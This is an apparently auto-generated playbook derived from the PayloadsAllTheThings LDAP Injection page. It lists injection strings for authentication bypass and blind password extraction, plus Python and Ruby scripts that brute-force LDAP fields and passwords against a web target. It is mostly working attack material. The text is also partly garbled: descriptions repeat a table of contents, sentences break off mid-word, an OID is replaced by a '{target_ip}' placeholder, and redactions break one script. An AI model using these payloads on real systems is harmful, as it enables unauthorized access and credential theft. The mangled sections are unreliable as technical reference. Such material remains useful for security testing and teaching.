# LDAP Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6226C65821F278AA`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: LDAP Injection/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/LDAP%20Injection/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `authentication_bypass`
**Platform:** Unknown
**Difficulty:** 

## Description

Methodology Authentication Bypass Blind Exploitation Defaults Attributes Exploiting userPassword Attribute Scripts Discover Valid LDAP Fields Special Blind LDAP Injection Labs References

## Concept

Methodology Authentication Bypass Blind Exploitation Defaults Attributes Exploiting userPassword Attribute Scripts Discover Valid LDAP Fields Special Blind LDAP Injection Labs References

## Objective

Reproduce the documented solution for LDAP Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Authentication Bypass
- Authentication Bypass (command 2)
- Blind Exploitation
- Defaults Attributes

## Tools

python

## Phases

### exploitation: Authentication Bypass

Attempt to manipulate the filter logic by injecting always-true conditions. Example 1: This LDAP query exploits logical operators in the query structure to potentially bypass authentication Example 2: This LDAP query exploits logical operators in the query structure to potentially bypass authentication

Documented artifact:
user  = *)(uid=*))(|(uid=*
pass  = password
query = (&(uid=*)(uid=*))(|(uid=*)(userPassword={MD5}X03MO1qnZdYdgyfeuILPmQ==))

### exploitation: Authentication Bypass (command 2)

Attempt to manipulate the filter logic by injecting always-true conditions. Example 1: This LDAP query exploits logical operators in the query structure to potentially bypass authentication Example 2: This LDAP query exploits logical operators in the query structure to potentially bypass authentication

Documented artifact:
user  = admin)(!(&(1=0
pass  = q))
query = (&(uid=admin)(!(&(1=0)(userPassword=q))))

### exploitation: Blind Exploitation

This scenario demonstrates LDAP blind exploitation using a technique similar to binary search or character-based brute-forcing to discover sensitive information like passwords. It relies on the fact that LDAP filters respond differently to queries based on whether the conditions match or not, without directly revealing the actual password. LDAP Filter Breakdown: &: Logical AND operator, meaning all conditions inside must be true. (sn=administrator): Matches entries where the sn (surname) attribu

Documented artifact:
(&(sn=administrator)(password=*))    : OK
(&(sn=administrator)(password=A*))   : KO
(&(sn=administrator)(password=B*))   : KO
...
(&(sn=administrator)(password=M*))   : OK
(&(sn=administrator)(password=<REDACTED_SECRET>  : KO
(&(sn=administrator)(password=<REDACTED_SECRET>  : KO
...
(&(sn=administrator)(password=<REDACTED_SECRET>  : OK
(&(sn=administrator)(password=<REDACTED_SECRET> : KO
(&(sn=administrator)(password=<REDACTED_SECRET> : KO
(&(sn=administrator)(password=<REDACTED_SECRET> : KO
...
(&(sn=administrator)(password=<REDACTED_SECRET> : OK
(&(sn=administrator)(password=<REDACTED_SECRET> : OK

**Expected:** revealing the actual password.

### analysis: Defaults Attributes

Can be used in an injection like *)(ATTRIBUTE_HERE=*

```bash
userPassword
surname
name
cn
sn
objectClass
mail
givenName
commonName
```

### exploitation: Exploiting userPassword Attribute

userPassword attribute is not a string like the cn attribute for example but it’s an OCTET STRING In LDAP, every object, type, operator etc. is referenced by an OID : octetStringOrderingMatch (OID {target_ip}). octetStringOrderingMatch (OID {target_ip}): An ordering matching rule that will perform a bit-by-bit comparison (in big endian ordering) of two octet string values until a difference is found. The first case in which a zero bit is found in one value but a one bit is found in another will caus

```bash
userPassword:{target_ip}:=\xx (\xx is a byte)
userPassword:{target_ip}:=\xx\xx
userPassword:{target_ip}:=\xx\xx\xx
```

### recon: Discover Valid LDAP Fields

Perform the documented Discover Valid LDAP Fields step.

```python
#!/usr/bin/python3
import requests
import string

fields = []
url = 'https://URL.com/'
f = open('dic', 'r')
world = f.read().split('\n')
f.close()

for i in world:
    r = requests.post(url, data = {'login':'*)('+str(i)+'=*))\x00', 'password':'bla'}) #Like (&(login=*)(ITER_VAL=*))\x00)(password=<REDACTED_SECRET>
    if 'TRUE CONDITION' in r.text:
        fields.append(str(i))

print(fields)
```

### exploitation: Special Blind LDAP Injection

Exploitation script by @noraj

```python
#!/usr/bin/python3
import requests, string
alphabet = string.ascii_letters + string.digits + "_@{}-/()!\"$%=^[]:;"

flag = ""
for i in range(50):
    print("[i] Looking for number " + str(i))
    for char in alphabet:
        r = requests.get("http://ctf.web?action=dir&search=admin*)(password=" + flag + char)
        if ("TRUE CONDITION" in r.text):
            flag += char
            print("[+] Flag: " + flag)
            break
```

### exploitation: Special Blind LDAP Injection (command 2)

Exploitation script by @noraj

```ruby
#!/usr/bin/env ruby
require 'net/http'
alphabet = [*'a'..'z', *'A'..'Z', *'0'..'9'] + '_@{}-/()!"$%=^[]:;'.split('')

flag = ''
(0..50).each do |i|
  puts("[i] Looking for number #{i}")
  alphabet.each do |char|
    r = Net::HTTP.get(URI("http://ctf.web?action=dir&search=admin*)(password=<REDACTED_SECRET>"))
    if /TRUE CONDITION/.match?(r)
      flag += char
      puts("[+] Flag: #{flag}")
      break
    end
  end
end
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `LDAP Injection/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/LDAP%20Injection/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
